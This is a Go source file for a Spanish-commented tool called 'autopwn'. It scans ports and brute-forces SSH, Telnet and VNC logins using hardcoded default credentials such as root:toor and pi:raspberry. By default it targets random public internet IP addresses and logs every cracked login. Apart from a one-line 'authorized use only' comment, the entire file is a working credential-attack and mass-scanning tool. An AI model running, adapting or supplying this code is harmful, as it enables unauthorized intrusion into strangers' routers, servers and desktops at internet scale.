// autopwn - escáner de puertos + brute-force (telnet/ssh/vnc) en un solo binario.
//
// Compilar (estático, portable):
//
//	CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o autopwn .
//
// Variables de entorno:
//
//	AUTOPWN_TARGETS=192.168.1.0/24,10.0.0.5   # IPs/CIDR; por defecto: públicas aleatorias
//	AUTOPWN_VERBOSE=1                          # logs detallados
//	AUTOPWN_RAW=1                              # dump de respuestas telnet crudas
//	AUTOPWN_VERIFY=0                           # desactivar la verificación de hits
//
// Uso responsable: solo contra sistemas propios o con autorización escrita.
package main

import (
	"context"
	"crypto/des"
	"encoding/binary"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/netip"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	"golang.org/x/crypto/ssh"
)

// ============================================================
// CONFIG
// ============================================================

const (
	scanWorkers   = 64
	attackWorkers = 16
	jobQueueSize  = 4096

	portTimeout = 1 * time.Second
	authTimeout = 5 * time.Second
	authDelay   = 100 * time.Millisecond

	bannerTimeout = 500 * time.Millisecond
	promptTimeout = 500 * time.Millisecond
	finalTimeout  = 1000 * time.Millisecond
)

var targetPorts = []int{22, 23, 3389, 5900, 5901}

var (
	verbose    = os.Getenv("AUTOPWN_VERBOSE") == "1"
	rawDump    = os.Getenv("AUTOPWN_RAW") == "1"
	verifyHit_ = os.Getenv("AUTOPWN_VERIFY") != "0"
)

// ============================================================
// TIPOS
// ============================================================

type credential struct{ User, Pass string }

type attackJob struct {
	Host string
	Port int
}

type hit struct {
	Proto string
	Host  string
	Port  int
	User  string
	Pass  string
}

// ============================================================
// CREDENCIALES POR DEFECTO
// ============================================================

var telnetCreds = []credential{
	{"admin", "admin"}, {"admin", "password"}, {"admin", "1234"},
	{"root", "root"}, {"root", "toor"}, {"root", "123456"},
	{"user", "user"}, {"guest", "guest"}, {"cisco", "cisco"},
	{"ubnt", "ubnt"}, {"support", "support"},
}

var sshCreds = []credential{
	{"root", "root"}, {"root", "toor"}, {"root", "123456"},
	{"root", "password"}, {"root", "admin"},
	{"admin", "admin"}, {"ubuntu", "ubuntu"}, {"pi", "raspberry"},
	{"user", "user"}, {"test", "test"},
}

var vncPasswords = []string{
	"", "password", "admin", "1234", "123456",
	"vnc", "letmein", "root", "toor", "P@ssw0rd",
}

// ============================================================
// LOGGING
// ============================================================

var logMu sync.Mutex

func logf(color, tag, format string, a ...any) {
	logMu.Lock()
	fmt.Printf("\x1b[%sm[%s] %-4s\x1b[0m %s\n",
		color, time.Now().Format("15:04:05"), tag,
		fmt.Sprintf(format, a...))
	logMu.Unlock()
}

func logInfo(f string, a ...any)    { logf("36", "INFO", f, a...) }
func logError(f string, a ...any)   { logf("31", "ERR", f, a...) }
func logCracked(f string, a ...any) { logf("1;32", "PWN", f, a...) }
func logDebug(f string, a ...any) {
	if verbose {
		logf("90", "DBG", f, a...)
	}
}

// ============================================================
// TARGETS
// ============================================================

func newTargetGen() func() string {
	env := strings.TrimSpace(os.Getenv("AUTOPWN_TARGETS"))
	if env == "" {
		return randomPublicIP
	}

	var targets []string
	for _, part := range strings.Split(env, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		if strings.Contains(part, "/") {
			targets = append(targets, expandCIDR(part)...)
		} else if _, err := netip.ParseAddr(part); err == nil {
			targets = append(targets, part)
		}
	}

	if len(targets) == 0 {
		logError("AUTOPWN_TARGETS no produjo targets válidos, usando aleatorios")
		return randomPublicIP
	}

	logInfo("cargados %d targets desde AUTOPWN_TARGETS", len(targets))
	var (
		mu  sync.Mutex
		idx int
	)
	return func() string {
		mu.Lock()
		defer mu.Unlock()
		t := targets[idx]
		idx = (idx + 1) % len(targets)
		return t
	}
}

func expandCIDR(s string) []string {
	p, err := netip.ParsePrefix(s)
	if err != nil {
		return nil
	}
	var out []string
	for a := p.Masked().Addr(); p.Contains(a); a = a.Next() {
		out = append(out, a.String())
		if len(out) >= 65536 {
			break
		}
	}
	return out
}

func randomPublicIP() string {
	for {
		v := rand.Uint32()
		b := [4]byte{byte(v >> 24), byte(v >> 16), byte(v >> 8), byte(v)}
		if !isPublicIPv4(b) {
			continue
		}
		return fmt.Sprintf("%d.%d.%d.%d", b[0], b[1], b[2], b[3])
	}
}

func isPublicIPv4(b [4]byte) bool {
	ip := net.IPv4(b[0], b[1], b[2], b[3])
	if ip.IsPrivate() || ip.IsLoopback() || ip.IsUnspecified() ||
		ip.IsMulticast() || ip.IsLinkLocalUnicast() || ip.IsLinkLocalMulticast() {
		return false
	}
	switch {
	case b[0] == 0:
		return false
	case b[0] == 100 && b[1] >= 64 && b[1] <= 127:
		return false
	case b[0] == 192 && b[1] == 0 && b[2] == 0:
		return false
	case b[0] == 198 && (b[1] == 18 || b[1] == 19):
		return false
	case b[0] == 198 && b[1] == 51 && b[2] == 100:
		return false
	case b[0] == 203 && b[1] == 0 && b[2] == 113:
		return false
	case b[0] >= 240:
		return false
	}
	return true
}

// ============================================================
// PORT SCAN
// ============================================================

func portOpen(host string, port int, timeout time.Duration) bool {
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return false
	}
	_ = conn.Close()
	return true
}

// ============================================================
// SSH
// ============================================================

func trySSH(host string, port int, user, pass string, timeout time.Duration) (bool, error) {
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	conn, err := net.DialTimeout("tcp", addr, timeout)
	if err != nil {
		return false, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))

	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.Password(pass)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         timeout,
		// Incluir ssh-rsa (SHA-1) para servidores antiguos que solo lo ofrecen.
		HostKeyAlgorithms: []string{
			ssh.KeyAlgoRSA,
			ssh.KeyAlgoRSASHA256,
			ssh.KeyAlgoRSASHA512,
			ssh.KeyAlgoED25519,
			ssh.KeyAlgoECDSA256,
			ssh.KeyAlgoECDSA384,
			ssh.KeyAlgoECDSA521,
		},
	}

	c, chans, reqs, err := ssh.NewClientConn(conn, addr, cfg)
	if err != nil {
		msg := err.Error()

		// Credenciales incorrectas: no es hit, no es error de red.
		if strings.Contains(msg, "unable to authenticate") ||
			strings.Contains(msg, "no supported methods") {
			return false, nil
		}

		// Errores de negociación: nunca deben producir un hit.
		if strings.Contains(msg, "no matching host key") ||
			strings.Contains(msg, "no common algorithm") ||
			strings.Contains(msg, "handshake failed") {
			logDebug("ssh %s:%d negotiation: %v", host, port, err)
			return false, nil
		}

		return false, err
	}

	_ = ssh.NewClient(c, chans, reqs).Close()
	return true, nil
}

// ============================================================
// TELNET
// ============================================================

func tryTelnet(host string, port int, user, pass string, timeout time.Duration) (bool, error) {
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return false, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))

	_, _ = conn.Write([]byte("\r\n"))

	banner := telnetRead(conn, bannerTimeout)
	lower := strings.ToLower(banner)
	if !strings.Contains(lower, "login") &&
		!strings.Contains(lower, "user") &&
		!strings.Contains(lower, "username") {
		return false, nil
	}

	_, _ = conn.Write([]byte(user + "\r\n"))
	afterUser := telnetRead(conn, promptTimeout)
	if !strings.Contains(strings.ToLower(afterUser), "pass") {
		return false, nil
	}

	_, _ = conn.Write([]byte(pass + "\r\n"))
	final := telnetRead(conn, finalTimeout)

	return telnetLoginSuccess(final), nil
}

// Clasificación conservadora: fallo primero, '>' nunca cuenta como éxito.
func telnetLoginSuccess(resp string) bool {
	lower := strings.ToLower(resp)

	failureMarkers := []string{
		"incorrect", "failed", "wrong", "invalid", "denied",
		"unauthorized", "not allowed", "authentication error",
		"try again", "try it again", "please try", "retry",
		"login incorrect", "access denied", "permission denied",
		"bad password", "bad login", "not authorized",
	}
	for _, m := range failureMarkers {
		if strings.Contains(lower, m) {
			return false
		}
	}

	if !strings.Contains(lower, "last login") {
		if strings.Contains(lower, "login:") ||
			strings.Contains(lower, "username:") ||
			strings.Contains(lower, "user name:") ||
			strings.Contains(lower, "password:") {
			return false
		}
	}

	successMarkers := []string{
		"last login", "logged in", "login successful",
		"welcome to", "successfully logged",
	}
	for _, m := range successMarkers {
		if strings.Contains(lower, m) {
			return true
		}
	}

	trimmedResp := strings.TrimRight(resp, "\r\n ")
	lines := strings.Split(trimmedResp, "\n")
	for i := len(lines) - 1; i >= 0 && i >= len(lines)-2; i-- {
		line := strings.TrimSpace(lines[i])
		if line == "" {
			continue
		}
		if strings.HasSuffix(line, "$") || strings.HasSuffix(line, "#") {
			return true
		}
	}

	return false
}

func telnetRead(conn net.Conn, window time.Duration) string {
	_ = conn.SetReadDeadline(time.Now().Add(window))
	var out []byte
	tmp := make([]byte, 512)
	for {
		n, err := conn.Read(tmp)
		if n > 0 {
			out = append(out, tmp[:n]...)
		}
		if err != nil {
			break
		}
	}
	s := stripIAC(out)
	if rawDump {
		logDebug("telnet raw: %q", s)
	}
	return s
}

func stripIAC(b []byte) string {
	var out []byte
	for i := 0; i < len(b); {
		if b[i] == 0xFF && i+1 < len(b) {
			cmd := b[i+1]
			if cmd >= 251 && cmd <= 254 && i+2 < len(b) {
				i += 3
			} else {
				i += 2
			}
			continue
		}
		out = append(out, b[i])
		i++
	}
	return string(out)
}

// ============================================================
// VNC (RFB 3.3 / 3.7 / 3.8)
// ============================================================

func tryVNC(host string, port int, password string, timeout time.Duration) (bool, error) {
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return false, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))
	return vncHandshake(conn, password)
}

func vncHandshake(conn net.Conn, password string) (bool, error) {
	banner := make([]byte, 12)
	if _, err := io.ReadFull(conn, banner); err != nil {
		return false, fmt.Errorf("vnc: banner: %w", err)
	}
	major, minor := parseRFBVersion(string(banner))
	if major == 0 {
		return false, fmt.Errorf("vnc: banner inválido %q", string(banner))
	}

	modern := major == 3 && minor >= 7
	reply := "RFB 003.003\n"
	if modern {
		reply = "RFB 003.008\n"
	}
	if _, err := conn.Write([]byte(reply)); err != nil {
		return false, err
	}

	var secType uint32
	if modern {
		n := make([]byte, 1)
		if _, err := io.ReadFull(conn, n); err != nil {
			return false, err
		}
		count := int(n[0])
		if count == 0 {
			rl := make([]byte, 4)
			if _, err := io.ReadFull(conn, rl); err != nil {
				return false, fmt.Errorf("vnc: servidor rechaza (sin motivo)")
			}
			l := binary.BigEndian.Uint32(rl)
			if l > 1024 {
				l = 1024
			}
			reason := make([]byte, l)
			_, _ = io.ReadFull(conn, reason)
			return false, fmt.Errorf("vnc: rechazado: %s", string(reason))
		}
		types := make([]byte, count)
		if _, err := io.ReadFull(conn, types); err != nil {
			return false, err
		}
		var chosen byte
		for _, t := range types {
			if t == 1 {
				chosen = 1
				break
			}
			if t == 2 && chosen == 0 {
				chosen = 2
			}
		}
		if chosen == 0 {
			return false, fmt.Errorf("vnc: sin tipos de seguridad soportados %v", types)
		}
		secType = uint32(chosen)
		if _, err := conn.Write([]byte{chosen}); err != nil {
			return false, err
		}
	} else {
		b := make([]byte, 4)
		if _, err := io.ReadFull(conn, b); err != nil {
			return false, err
		}
		secType = binary.BigEndian.Uint32(b)
	}

	switch secType {
	case 1:
		// None
	case 2:
		challenge := make([]byte, 16)
		if _, err := io.ReadFull(conn, challenge); err != nil {
			return false, err
		}
		resp, err := vncEncrypt(challenge, password)
		if err != nil {
			return false, err
		}
		if _, err := conn.Write(resp); err != nil {
			return false, err
		}
	default:
		return false, fmt.Errorf("vnc: tipo de seguridad no soportado %d", secType)
	}

	needResult := secType == 2 || (major == 3 && minor >= 8)
	if needResult {
		res := make([]byte, 4)
		if _, err := io.ReadFull(conn, res); err != nil {
			return false, err
		}
		if binary.BigEndian.Uint32(res) != 0 {
			return false, nil
		}
	}

	if _, err := conn.Write([]byte{1}); err != nil {
		return false, err
	}
	si := make([]byte, 24)
	if _, err := io.ReadFull(conn, si); err != nil {
		return false, err
	}
	return true, nil
}

func parseRFBVersion(s string) (int, int) {
	s = strings.TrimRight(s, "\r\n\x00")
	if !strings.HasPrefix(s, "RFB ") {
		return 0, 0
	}
	parts := strings.SplitN(strings.TrimSpace(s[4:]), ".", 2)
	if len(parts) != 2 {
		return 0, 0
	}
	major, err1 := strconv.Atoi(parts[0])
	minor, err2 := strconv.Atoi(parts[1])
	if err1 != nil || err2 != nil {
		return 0, 0
	}
	return major, minor
}

func vncEncrypt(challenge []byte, password string) ([]byte, error) {
	var key [8]byte
	for i := 0; i < len(password) && i < 8; i++ {
		key[i] = reverseBits(password[i])
	}
	block, err := des.NewCipher(key[:])
	if err != nil {
		return nil, err
	}
	out := make([]byte, 16)
	block.Encrypt(out[0:8], challenge[0:8])
	block.Encrypt(out[8:16], challenge[8:16])
	return out, nil
}

func reverseBits(b byte) byte {
	var r byte
	for i := 0; i < 8; i++ {
		r = (r << 1) | (b & 1)
		b >>= 1
	}
	return r
}

// ============================================================
// VERIFICACIÓN DE HITS
// ============================================================

func verifyHit(proto, host string, port int, user, pass string) bool {
	switch proto {
	case "ssh":
		ok, err := trySSH(host, port, user, pass, authTimeout)
		return err == nil && ok
	case "telnet":
		ok, err := tryTelnet(host, port, user, pass, authTimeout)
		return err == nil && ok
	case "vnc":
		ok, err := tryVNC(host, port, pass, authTimeout)
		return err == nil && ok
	}
	return false
}

// ============================================================
// BRUTE-FORCE
// ============================================================

func bruteSSH(ctx context.Context, job attackJob, hits chan<- hit) {
	for _, c := range sshCreds {
		if ctx.Err() != nil {
			return
		}
		ok, err := trySSH(job.Host, job.Port, c.User, c.Pass, authTimeout)
		if err != nil {
			logDebug("ssh %s:%d err: %v", job.Host, job.Port, err)
			continue
		}
		if ok {
			if !verifyHit_ || verifyHit("ssh", job.Host, job.Port, c.User, c.Pass) {
				sendHit(ctx, hits, hit{"ssh", job.Host, job.Port, c.User, c.Pass})
				return
			}
			logDebug("ssh %s:%d verificación falló para %s:%s", job.Host, job.Port, c.User, c.Pass)
		}
		time.Sleep(authDelay)
	}
	logDebug("ssh %s:%d sin credenciales", job.Host, job.Port)
}

func bruteTelnet(ctx context.Context, job attackJob, hits chan<- hit) {
	for _, c := range telnetCreds {
		if ctx.Err() != nil {
			return
		}
		ok, err := tryTelnet(job.Host, job.Port, c.User, c.Pass, authTimeout)
		if err != nil {
			logDebug("telnet %s:%d err: %v", job.Host, job.Port, err)
			continue
		}
		if ok {
			if !verifyHit_ || verifyHit("telnet", job.Host, job.Port, c.User, c.Pass) {
				sendHit(ctx, hits, hit{"telnet", job.Host, job.Port, c.User, c.Pass})
				return
			}
			logDebug("telnet %s:%d verificación falló para %s:%s", job.Host, job.Port, c.User, c.Pass)
		}
		time.Sleep(authDelay)
	}
	logDebug("telnet %s:%d sin credenciales", job.Host, job.Port)
}

func bruteVNC(ctx context.Context, job attackJob, hits chan<- hit) {
	for _, pw := range vncPasswords {
		if ctx.Err() != nil {
			return
		}
		ok, err := tryVNC(job.Host, job.Port, pw, authTimeout)
		if err != nil {
			logDebug("vnc %s:%d err: %v", job.Host, job.Port, err)
			continue
		}
		if ok {
			if !verifyHit_ || verifyHit("vnc", job.Host, job.Port, "", pw) {
				sendHit(ctx, hits, hit{"vnc", job.Host, job.Port, "", pw})
				return
			}
			logDebug("vnc %s:%d verificación falló para %q", job.Host, job.Port, pw)
		}
		time.Sleep(authDelay)
	}
	logDebug("vnc %s:%d sin credenciales", job.Host, job.Port)
}

func sendHit(ctx context.Context, hits chan<- hit, h hit) {
	select {
	case hits <- h:
	case <-ctx.Done():
	}
}

// ============================================================
// WORKERS
// ============================================================

func scanner(ctx context.Context, wg *sync.WaitGroup, jobs chan<- attackJob,
	nextTarget func() string, scanned *uint64) {
	defer wg.Done()
	for ctx.Err() == nil {
		host := nextTarget()
		for _, port := range targetPorts {
			if ctx.Err() != nil {
				return
			}
			atomic.AddUint64(scanned, 1)
			if !portOpen(host, port, portTimeout) {
				continue
			}
			select {
			case jobs <- attackJob{Host: host, Port: port}:
			case <-ctx.Done():
				return
			}
		}
	}
}

func attacker(ctx context.Context, wg *sync.WaitGroup, jobs <-chan attackJob, hits chan<- hit) {
	defer wg.Done()
	for {
		select {
		case <-ctx.Done():
			return
		case job, ok := <-jobs:
			if !ok {
				return
			}
			switch job.Port {
			case 22:
				bruteSSH(ctx, job, hits)
			case 23:
				bruteTelnet(ctx, job, hits)
			case 5900, 5901:
				bruteVNC(ctx, job, hits)
			case 3389:
				logDebug("rdp %s:%d (no implementado, saltado)", job.Host, job.Port)
			}
		}
	}
}

// ============================================================
// MAIN
// ============================================================

func main() {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	nextTarget := newTargetGen()

	jobs := make(chan attackJob, jobQueueSize)
	hits := make(chan hit, 256)

	var wg sync.WaitGroup
	var scanned, found uint64

	logInfo("Spinning up...")
	if verifyHit_ {
		logInfo("verificación de hits ACTIVA (reintento antes de reportar)")
	} else {
		logInfo("verificación de hits DESACTIVADA")
	}

	logInfo("Starting portscans (%d workers)...", scanWorkers)
	for i := 0; i < scanWorkers; i++ {
		wg.Add(1)
		go scanner(ctx, &wg, jobs, nextTarget, &scanned)
	}

	logInfo("Starting attacker module (%d workers)...", attackWorkers)
	for i := 0; i < attackWorkers; i++ {
		wg.Add(1)
		go attacker(ctx, &wg, jobs, hits)
	}

	var collectorWG sync.WaitGroup
	collectorWG.Add(1)
	go func() {
		defer collectorWG.Done()
		for h := range hits {
			atomic.AddUint64(&found, 1)
			if h.User != "" {
				logCracked("%-6s %s:%d  %s:%s", h.Proto, h.Host, h.Port, h.User, h.Pass)
			} else {
				logCracked("%-6s %s:%d  password=%q", h.Proto, h.Host, h.Port, h.Pass)
			}
		}
	}()

	go func() {
		t := time.NewTicker(15 * time.Second)
		defer t.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-t.C:
				logInfo("progress: %d puertos escaneados, %d hits",
					atomic.LoadUint64(&scanned),
					atomic.LoadUint64(&found))
			}
		}
	}()

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	<-sig

	logInfo("Shutting down...")
	cancel()
	wg.Wait()
	close(hits)
	collectorWG.Wait()

	logInfo("done — %d puertos escaneados, %d hits",
		atomic.LoadUint64(&scanned),
		atomic.LoadUint64(&found))
}
